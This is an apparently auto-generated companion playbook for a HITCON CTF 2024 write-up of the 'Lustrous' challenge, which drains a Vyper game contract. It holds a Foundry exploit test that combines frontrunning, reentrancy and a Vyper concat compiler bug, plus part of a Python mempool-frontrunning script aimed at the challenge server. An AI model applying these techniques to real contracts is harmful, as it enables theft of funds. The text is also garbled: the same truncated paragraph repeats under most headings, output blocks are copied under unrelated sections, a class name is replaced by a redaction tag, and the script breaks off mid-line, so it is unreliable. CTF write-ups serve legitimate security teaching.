# Lustrous [11 solves / 327 points] [Solved after CTF ended]

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-398D346B28490025`
> Repository: Kaiziron/hitcon-ctf-2024-quals-writeup
> Original path: lustrous.md
> Source: https://github.com/Kaiziron/hitcon-ctf-2024-quals-writeup/blob/fd57ab1b2191f1b074255afb9cc66ef5b2b21c57/lustrous.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

This is a tough challenge, I did not solve this during the CTF. During the CTF, I passed the first 2 stages quickly with frontrunning, however I was completely stuck on the last stage until the CTF end. I was trying really hard to look for all possible bugs in the code, but I cant think of any way to win the last stage. Actually, the bug to win the last stage is a bug in the vyper compiler, and I was in a completely wrong direction. The goal of this challenge is to completely drain the land_of_the_lustrous.vy contract : We can register as master and create gem with 1 ether to fight the lunarians, and if we can beat all of them, we will get all ether of the contract : The last lunarian has a significantly larger health and attack than the first 2 lunarians : Initially, we have 1.5 ether, and the contract has 1 million ether, we can create 1 gem. In order to start a battle, we have to solv

## Concept

This is a tough challenge, I did not solve this during the CTF. During the CTF, I passed the first 2 stages quickly with frontrunning, however I was completely stuck on the last stage until the CTF end. I was trying really hard to look for all possible bugs in the code, but I cant think of any way to win the last stage. Actually, the bug to win the last stage is a bug in the vyper compiler, and I was in a completely wrong direction. The goal of this challenge is to completely drain the land_of_the_lustrous.vy contract : We can register as master and create gem with 1 ether to fight the lunarians, and if we can beat all of them, we will get all ether of the contract : The last lunarian has a significantly larger health and attack than the first 2 lunarians : Initially, we have 1.5 ether, and the contract has 1 million ether, we can create 1 gem. In order to start a battle, we have to solv

## Objective

Reproduce the documented solution for Lustrous [11 solves / 327 points] [Solved after CTF ended] and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Description :
- Description : (command 2)
- Description : (command 3)
- Foundry test

## Tools

netcat, python

## Phases

### analysis: Description :

This is a tough challenge, I did not solve this during the CTF. During the CTF, I passed the first 2 stages quickly with frontrunning, however I was completely stuck on the last stage until the CTF end. I was trying really hard to look for all possible bugs in the code, but I cant think of any way to win the last stage. Actually, the bug to win the last stage is a bug in the vyper compiler, and I was in a completely wrong direction. The goal of this challenge is to completely drain the land_of_t

Documented artifact:
"In a world inhabited by crystalline lifeforms called The Lustrous, every unique gem must fight for their way of life against the threat of lunarians who would turn them into decorations." – Land of the Lustrous

nc lustrous.chal.hitconctf.com 31337

lustrous-e8b4ee1f74b5f0f2392436f5def8bc5ede435bbf.tar.gz

Author: minaminao (DeFiHackLabs)

**Expected:** 0xd45754f8
0000000000000000000000000000000000000000000000000000000000000020
0000000000000000000000000000000000000000000000000000000000000060
ffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffa0
...
>>> 0x00ffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff
452312848583266388373324160190187140051835877600158453279131187530910662655

### analysis: Description : (command 2)

This is a tough challenge, I did not solve this during the CTF. During the CTF, I passed the first 2 stages quickly with frontrunning, however I was completely stuck on the last stage until the CTF end. I was trying really hard to look for all possible bugs in the code, but I cant think of any way to win the last stage. Actually, the bug to win the last stage is a bug in the vyper compiler, and I was in a completely wrong direction. The goal of this challenge is to completely drain the land_of_t

```python
@external
@view
def is_solved() -> bool:
    return self.balance == 0
```

**Expected:** 0xd45754f8
0000000000000000000000000000000000000000000000000000000000000020
0000000000000000000000000000000000000000000000000000000000000060
ffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffa0
...
>>> 0x00ffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff
452312848583266388373324160190187140051835877600158453279131187530910662655

### analysis: Description : (command 3)

This is a tough challenge, I did not solve this during the CTF. During the CTF, I passed the first 2 stages quickly with frontrunning, however I was completely stuck on the last stage until the CTF end. I was trying really hard to look for all possible bugs in the code, but I cant think of any way to win the last stage. Actually, the bug to win the last stage is a bug in the vyper compiler, and I was in a completely wrong direction. The goal of this challenge is to completely drain the land_of_t

```python
if self.gems[gem_id].status == GemStatus.ACTIVE \
        and (lunarian.health <= 0 or lunarian.health < self.gems[gem_id].health):
        if self.stage == 0:
            send(self.master_addr, as_wei_value(1, "ether"))
            self.stage += 1
        elif self.stage == 1:
            send(self.master_addr, as_wei_value(2, "ether"))
            self.stage += 1
        elif self.stage == 2:
            send(self.master_addr, self.balance)
            # congratz :)
```

**Expected:** 0xd45754f8
0000000000000000000000000000000000000000000000000000000000000020
0000000000000000000000000000000000000000000000000000000000000060
ffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffa0
...
>>> 0x00ffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff
452312848583266388373324160190187140051835877600158453279131187530910662655

### analysis: Foundry test

So we can just exploit the remote instance and get flag I wrote a python script to monitor the mempool and frontrun transactions calling battle() to get our ideal result (win/lose/draw) : At first, we will keep deploy the exploit contract until it doesnt revert and get an ideal gem that will become inactive but not destroyed after one attack from the 1st lunarian. Then frontrun the battle and win it to earn 1 ether, and frontrun another battle get a draw to reset the stage back to 0. Then we can

```solidity
// SPDX-License-Identifier: MIT
pragma solidity >=0.8.0;

import "../../lib/utils/VyperDeployer.sol";
import "forge-std/Test.sol";
import "../ILustrous.sol";
import "../Exploit.sol";

contract lustrousTest is Test {
    VyperDeployer vyperDeployer = new VyperDeployer();
    ILustrous lustrous;

    function setUp() public {
        vm.roll(4);

        vm.deal(address(vyperDeployer), 1000000 ether);
        lustrous = ILustrous(vyperDeployer.deployContract("land_of_the_lustrous"));
    }

    function testRun() public {
        console.log("stage :", lustrous.stage());
 
        lustrousExploit exploit = new <REDACTED_FLAG>(lustrous);

        uint8[] memory action = new uint8[](100);
        for (uint i; i < action.length; i++) {
            action[i] = uint8(uint256(keccak256(abi.encodePacked(i))) % 3);
        }

        // frontrun to set correct answer
        uint8[] memory ans = new uint8[](100);
        for (uint i; i < ans.length; i++) {
            ans[i] = (action[i] + 1) % 3;
        }
        exploit.setAnswer(ans);

        vm.prank(address(vyperDeployer));
        lustrous.battle(action);

        action = new uint8[](200);
        for (uint i; i < action.length; i++) {
            action[i] = uint8(uint256(keccak256(abi.encodePacked(i))) % 3);
        }

        ans = new uint8[](200);
        for (uint i; i < ans.length; i++) {
            ans[i] = action[i];
        }
        // draw to reset stage back to 0 without losing health
        exploit.setAnswer(ans);

        vm.prank(address(vyperDeployer));
        lustrous.battle(action);

        // buy a new gem with the earned 1 ether in the first battle
        exploit.buy_gem();
        
        // assign the 2nd gem
        exploit.assign_gem(1);

        action = new uint8[](100);
        for (uint i; i < action.length; i++) {
            action[i] = uint8(uint256(keccak256(abi.encodePacked(i))) % 3);
        }

        ans = new uint8[](100);
        for (uint i; i < ans.length; i++) {
            ans[i] = (action[i] + 2) % 3;
        }
        // intentionally lose in the first attack so 2nd gem become inactive
        exploit.setAnswer(ans);

        vm.prank(address(vyperDeployer));
        lustrous.battle(action);

        // assign the 1st gem that is active
        exploit.assign_gem(0);

        action = new uint8[](100);
        for (uint i; i < action.length; i++) {
            action[i] = uint8(uint256(keccak256(abi.encodePacked(i))) % 3);
        }

        ans = new uint8[](100);
        for (uint i; i < ans.length; i++) {
            ans[i] = (action[i] + 1) % 3;
        }
        // frontrun to win once
        exploit.setAnswer(ans);

        vm.prank(address(vyperDeployer));
        lustrous.battle(action);

        action = new uint8[](200);
        for (uint i; i < action.length; i++) {
            action[i] = uint8(uint256(keccak256(abi.encodePacked(i))) % 3);
        }

        ans = new uint8[](200);
        for (uint i; i < ans.length; i++) {
            ans[i] = (action[i] + 2) % 3;
        }
        // intentionally lose, so health become negative, then reenter to merge_gem and exploit the concat bug to get huge amount of health
        exploit.setAnswer(ans);
        exploit.setReenter();

        vm.prank(address(vyperDeployer));
        lustrous.battle(action);

        action = new uint8[](300);
        for (uint i; i < action.length; i++) {
            action[i] = uint8(uint256(keccak256(abi.encodePacked(i))) % 3);
        }

        ans = new uint8[](300);
        for (uint i; i < ans.length; i++) {
            ans[i] = (action[i] + 1) % 3;
        }
        // even we cant kill the 3rd lunarian, our health is larger than it so we still win
        exploit.setAnswer(ans);

        vm.prank(address(vyperDeployer));
        lustrous.battle(action);

        console.log("stage :", lustrous.stage());
        console.log("isSolved:", lustrous.is_solved());
    }
}
```

**Expected:** Ran 1 test for src/test/Lustrous.t.sol:lustrousTest
[PASS] testRun() (gas: 4237525)
Logs:
  stage : 0
  stage : 2
  isSolved: true

Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 4.29s (43.35ms CPU time)

Ran 1 test suite in 4.29s (4.29s CPU time): 1 tests passed, 0 failed, 0 skipped (1 total tests)

### analysis: Foundry test (command 2)

So we can just exploit the remote instance and get flag I wrote a python script to monitor the mempool and frontrun transactions calling battle() to get our ideal result (win/lose/draw) : At first, we will keep deploy the exploit contract until it doesnt revert and get an ideal gem that will become inactive but not destroyed after one attack from the 1st lunarian. Then frontrun the battle and win it to earn 1 ether, and frontrun another battle get a draw to reset the stage back to 0. Then we can

```python
from web3 import Web3, HTTPProvider
from web3.middleware import geth_poa_middleware
from threading import Thread
from eth_account import Account
import sys

if len(sys.argv) != 2:
	print("wrong argument")
	exit()

arg = sys.argv[1]
if arg == "win":
	choice = 1
elif arg == "lose":
	choice = 2
elif arg == "draw":
	choice = 0

# uuid = '3990522a-216d-4f04-aaf5-97cd3f7542fb'
# web3 = Web3(HTTPProvider(f'http://localhost:8545/{uuid}'))
uuid = 'a62ad90c-16a3-4dd5-bb57-8cd018bdb98a'
web3 = Web3(HTTPProvider(f'http://lustrous.chal.hitconctf.com:8545/{uuid}'))

web3.middleware_onion.inject(geth_poa_middleware, layer=0) 

pending_filter = web3.eth.filter('pending')

done = False

exploitAddress = '0x095F62FaE3CEc65e31324b0713232A983Cc1cE24'
exploitAbi = [{"inputs":[{"internalType":"contract ILustrous","name":"_lustrous","type":"address"}],"stateMutability":"payable","type":"constructor"},{"inputs":[],"stateMutability":"payable","type":"fallback"},{"inputs":[{"internalType":"uint256","name":"","type":"uint256"}],"stateMutability":"view","type":"function","name":"ans","outputs":[{"internalType":"uint8","name":"","type":"uint8"}]},{"inputs":[{"internalType":"uint32","name":"sequence","type":"uint32"}],"stateMutability":"nonpayable","type":"function","name":"assign_gem"},{"inputs":[],"stateMutability":"nonpayable","type":"function","name":"buy_gem"},{"inputs":[{"internalType":"uint256","name":"round","type":"uint256"},{"internalType":"int256","name":"lunarian_health","type":"int256"}],"stateMutability":"nonpayable","type":"function","name":"decide_continue_battle","outputs":[{"internalType":"bool","name":"","type":"bool"}]},{"inputs":[],"stateMutability":"view","type":"function","name":"get_actions","outputs":[{"internalType":"uint8[]","name":"","type":"uint8[]"}]},{"inputs":[{"internalType":"address","name":"master_addr","type":"address"},{"internalType":"uint32","name":"sequence","type":"uint32"}],"stateMutability":"pure","type":"function","name":"get_gem_id","outputs":[{"internalType":"bytes32","name":"","type":"bytes32"}]},{"inputs":[],"stateMutability":"view","type":"function","name":"lustrous","outputs":[{"internalType":"contract ILustrous","name":"","type":"address"}]},{"inputs":[],"stateMutability":"view","type":"function","name":"reenter","outputs":[{"internalType":"bool","name":"","type":"bool"}]},{"inputs":[{"internalType":"uint8[]","name":"_ans","type":"uint8[]"}],"stateMutability":"nonpayable","type":"function","name":"setAnswer"},{"inputs":[],"stateMutability":"nonpayable","type":"function","name":"setReenter"}]
exploit_instance = web3.eth.contract(address=exploitAddress, abi=exploitAbi)

lustrousAddress = '0x9ae5b5E723B4b52f2733a29FC4f6341DbB66c7e2'
lustrousAbi = [{"inputs":[{"internalType":"uint32","name":"sequence","type":"uint32"}],"stateMutability":"nonpayable","type":"function","name":"assign_gem"},{"inputs":[{"internalType":"address","name":"arg0","type":"address"}],"stateMutability":"view","type":"function","name":"assigned_gems","outputs":[{"internalType":"uint32","name":"","type":"uint32"}]},{"inputs":[{"internalType":"uint8[]","name":"lunarian_actions","type":"uint8[]"}],"stateMutability":"nonpayable","type":"function","name":"battle","outputs":[{"internalType":"bool","name":"","type":"bool"},{"internalType":"int256","name":"","type":"int256"},{"internalType":"int256","name":"","type":"int256"}]},{"inputs":[],"stateMutability":"payable","type":"function","name":"continue_battle"},{"inputs":[{"internalType":"address","name":"arg0","type":"address"}],"stateMutability":"view","type":"function","name":"continued","outputs":[{"internalType":"bool","name":"","type":"bool"}]},{"inputs":[],"stateMutability":"payable","type":"function","name":"create_gem","outputs":[{"internalType":"struct Gem","name":"","type":"tuple","components":[{"internalType":"int256","name":"health","type":"int256"},{"internalType":"int256","name":"max_health","type":"int256"},{"internalType":"int256","name":"attack","type":"int256"},{"internalType":"int256","name":"hardness","type":"int256"},{"internalType":"enum GemStatus","name":"status","type":"uint8"}]}]},{"inputs":[{"internalType":"bytes32","name":"arg0","type":"bytes32"}],"stateMutability":"view","type":"function","name":"gems","outputs":[{"internalType":"struct Gem","name":"","type":"tuple","components":[{"internalType":"int256","name":"health","type":"int256"},{"internalType":"int256","name":"max_health","type":"int256"},{"internalType":"int256","name":"attack","type":"int256"},{"internalType":"int256","name":"hardness","type":"int256"},{"internalType":"enum GemStatus","name":"status","type":"uint8"}]}]},{"inputs":[],"stateMutability":"view","type":"function","name":"is_solved","outputs":[{"internalType":"bool","name":"","type":"bool"}]},{"inputs":[],"stateMutability":"view","type":"function","name":"lunarian_addr","outputs":[{"internalType":"address","name":"","type":"address"}]},{"inputs":[],"stateMutability":"view","type":"function","name":"master_addr","outputs":[{"
```

**Expected:** Ran 1 test for src/test/Lustrous.t.sol:lustrousTest
[PASS] testRun() (gas: 4237525)
Logs:
  stage : 0
  stage : 2
  isSolved: true

Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 4.29s (43.35ms CPU time)

Ran 1 test suite in 4.29s (4.29s CPU time): 1 tests passed, 0 failed, 0 skipped (1 total tests)

## Source

- Repository: `Kaiziron/hitcon-ctf-2024-quals-writeup`
- Path: `lustrous.md`
- Commit: `fd57ab1b2191f1b074255afb9cc66ef5b2b21c57`
- URL: https://github.com/Kaiziron/hitcon-ctf-2024-quals-writeup/blob/fd57ab1b2191f1b074255afb9cc66ef5b2b21c57/lustrous.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
